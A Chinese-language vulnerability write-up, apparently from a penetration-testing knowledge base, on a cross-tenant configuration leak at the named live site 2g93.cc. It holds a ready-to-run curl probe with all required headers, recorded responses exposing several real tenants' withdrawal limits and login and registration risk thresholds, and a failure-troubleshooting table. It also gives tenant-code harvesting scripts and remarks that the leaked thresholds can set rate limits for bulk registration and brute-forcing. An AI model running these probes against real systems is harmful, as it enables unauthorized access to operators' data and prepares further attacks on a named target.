# 2g93.cc 匿名租户配置接口完全信任客户端 x-tenant-code 头 → 跨租户读取任意运营商完整运营配置

## 一、原理

会员侧 `/clientapi/LIVE-MEMBER/noauth/*` 属匿名白名单。其中
`GET /clientapi/LIVE-MEMBER/noauth/tenant/getBaseConfig`
**零认证**（不需要 x-auth-token，甚至不需要任何账号），并且把客户端可控的请求头 `x-tenant-code` 直接当作租户选择键：
服务端不做「该租户是否与请求者身份匹配」的任何校验，只按头里的 tenantCode 去查库并回吐该租户的完整运营配置对象（100 个字段）。

租户码本身可从同站前端 bundle 里 grep 出来（前端硬编码了多个租户常量分支，如 `w={tenantCode:"9BYL",orderNoList:...}`、`tenant==="008U"`），也可从 SvelteKit 首页 `window._d(...)` 内联配置块的 `env.tenant` 取得本租户值（见 kb#642）。

## 二、前置条件

- 目标 HTTPS 443 可达，**无需账号 / Cookie / x-auth-token / 签名**
- 必须带齐最小业务头族（缺 `app-info` 会落 302，这是最常见的假阴性）：
  `x-tenant-code` / `x-timestamp`（毫秒）/ `x-device-id`（`H5|<32hex>`）/ `x-app-version`（2.5.1）/ `x-channel`（H5）/ `app-info`（JSON）
- 至少两个候选租户码（本租户值从首页 env 取，他租户码从前端 bundle 常量分支 grep）

## 三、复现（curl，照抄）

```bash
T=https://<target>
TS=$(date +%s%3N)
DEV='H5|7fa02576control channel4caae60f35557a606725a2'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

probe() {   # $1 = tenantCode
  curl -sk --noproxy '*' -A "$UA" \
    -w '\n[http=%{http_code} size=%{size_download}]\n' \
    "$T/clientapi/LIVE-MEMBER/noauth/tenant/getBaseConfig" \
    -H 'accept: application/json, text/plain, */*' \
    -H "x-tenant-code: $1" \
    -H "x-timestamp: $TS" \
    -H "x-device-id: $DEV" \
    -H 'x-app-version: 2.5.1' \
    -H 'x-channel: H5' \
    -H 'app-info: {"os":"Android","channel":"ZH9B","clientVersion":"1.0.0"}' \
    -H 'lang: zh_CN'
}

probe <本租户码>       # 基线
probe <他租户码A>      # 跨租户
probe <他租户码B>      # 跨租户（第二例）
probe ZZZ999           # 阴性对照：不存在的租户
```

实测样本（2g93.cc，2026-11-10）：

| x-tenant-code | HTTP | len | data |
|---|---|---|---|
| 2GAMXPJ | 200 | 2573 | id=88，withdrawMaxAmount=1000000、withdrawMinAmount=10、oneLevelRakeBack=0.1、ipRegistNum=50、liveShow=0、followBetMainSwitch=0、virtualUserCount=15652 |
| 9BYL | 200 | 2847 | **id=3**，withdrawMaxAmount=50000000、withdrawMinAmount=100、oneLevelRakeBack=30.0、twoLevelRakeBack=10.0、ipRegistNum=200、ipLoginNum=1000、passwordWrongNum=5、bankBindNum=5、liveShow=1、followBetMainSwitch=1、virtualUserCount=53554、maintainInfo="…我司于北京时间：8月13日20:10-21:15进行维护…" |
| 008U | 200 | 2852 | **id=84**，withdrawMaxAmount=500000000、withdrawMinAmount=50、oneLevelRakeBack=30.0、ipRegistNum=999、ipLoginNum=999、betAmount=2、bankBindNum=0、virtualUserCount=15653 |
| ZZZ999 | 200 | 99 | `{"success":true,"code":"200","msg":"success","data":null}` |

响应头 `response-encrypt: false`（明文，不需要解密）。

## 四、判据（三档分离，缺一不可）

1. **跨租户命中**：把 `x-tenant-code` 从本租户码换成他租户码后，返回的对象 `id` / `tenantCode` / `withdrawMaxAmount` / `oneLevelRakeBack` / `virtualUserCount` 等字段**逐项与本租户不同**，且 `tenantCode` 回显的就是请求头里那个值。
2. **存在性对照（排除统一兜底）**：不存在的租户（如 `ZZZ999`）返回 `data:null`（99B），而真实租户返回完整 100 字段对象 ⇒ 说明服务端是"按头查库命中记录"，不是无脑回同一份兜底配置。
3. **证伪条件**：换头后若仍返回本租户（如 id=88）的全套字段且逐字节同形 ⇒ "服务端按头选租户"不成立，本结论推翻。实测返回的是 id=3 / id=84 的另一套配置，证伪条件不成立。

## 五、影响边界（如实声明，勿夸大）

该接口**只回运营配置，不回资金与账户数据**。同一会员 token 在正确租户下可读余额/活动；把 `x-tenant-code` 改成他租户后，业务接口返回 `{"code":"401","msg":"未登录，请登录后重试~"}` —— 说明业务层的身份由 token 自带的 tenantCode 决定，**换头不能跨租户读账户或领取活动**（该跨租户入账/领取假设已实测证否）。

因此定性为：**多租户数据访问控制验证 / 租户隔离缺失（配置面）**，medium。

泄露内容的价值：
- `withdrawMaxAmount` / `withdrawMinAmount` / `withdrawInterval`：提现限额与频次
- `oneLevelRakeBack` / `twoLevelRakeBack`：返水比例（可推算资金成本模型）
- `ipRegistNum` / `ipLoginNum` / `passwordWrongNum`：注册登录风控阈值（直接指导后续批量注册/爆破的限速参数）
- `liveShow` / `followBetMainSwitch` / `newPromotionActiveSwitch` / `invitationCodeSwitch`：功能开关真值表
- `maintainInfo`：维护公告，可确认维护窗口

## 六、失败常见原因

| 现象 | 原因 / 处理 |
|---|---|
| 302 跳转 | 缺 `app-info` 头（该头是网关的路由/端识别条件，最容易漏）；或漏 `x-channel` / `x-app-version` |
| 200 但 `data:null` | 租户码不存在或大小写/拼写不符（本族租户码为全大写字母+数字，如 `2GAMXPJ` / `9BYL` / `008U`）；先用本租户码（首页 env.tenant 一定正确）验证通道健在 |
| 401 /「未登录」 | 打到了非 `noauth` 前缀的接口；本接口路径必须完整含 `/noauth/` |
| `x-timestamp` 报错 | 必须是**毫秒**时间戳（13 位），秒级会被判过期 |
| 换头后仍回本租户配置 | 该实例的租户键不是 `x-tenant-code`（可能改从 `domain` / `Origin` / query 取），或者网关做了租户-域名绑定；改从 `Origin`/`Referer`/子域名维度再试 |
| 前端 bundle 里找不到他租户码 | 只硬编码了本租户：改从 `.map`/sourcemap、多语言包、公告文案、或同族兄弟站首页 env.tenant 收集 |

## 七、租户码收集方法（可复用）

```bash
# 1) 本租户（权威）：首页 SvelteKit 内联配置块
curl -s -k "$T/" -o root.html
python3 - <<'PY'
import re, base64
h = open('root.html', encoding='utf-8', errors='ignore').read()
m = re.search(r'_d\("([A-Za-z0-9+/=]+)"\)', h)
d = base64.b64decode(m.group(1)).decode('utf-8', 'replace')
print(re.findall(r'tenant\s*:\s*"([A-Za-z0-9]+)"', d))
PY

# 2) 他租户：全部前端 chunk 里 grep 租户常量
grep -rhoE 'tenantCode\s*:\s*"[A-Za-z0-9]{2,12}"' <chunks_dir>/*.js | sort -u
grep -rhoE 'tenant\s*===\s*"[A-Za-z0-9]{2,12}"' <chunks_dir>/*.js | sort -u
```

## 八、留档

`/root/artex/data/tasks/171/i53310/{tenant_probe.jsonl, baseline.jsonl, cfg_all.json}`（逐发请求/响应原文、三租户并排差异表）；静态候选来源 `/root/artex/data/tasks/171/i30499/js/`（一次 grep 得到 9BYL/008U 硬编码常量）。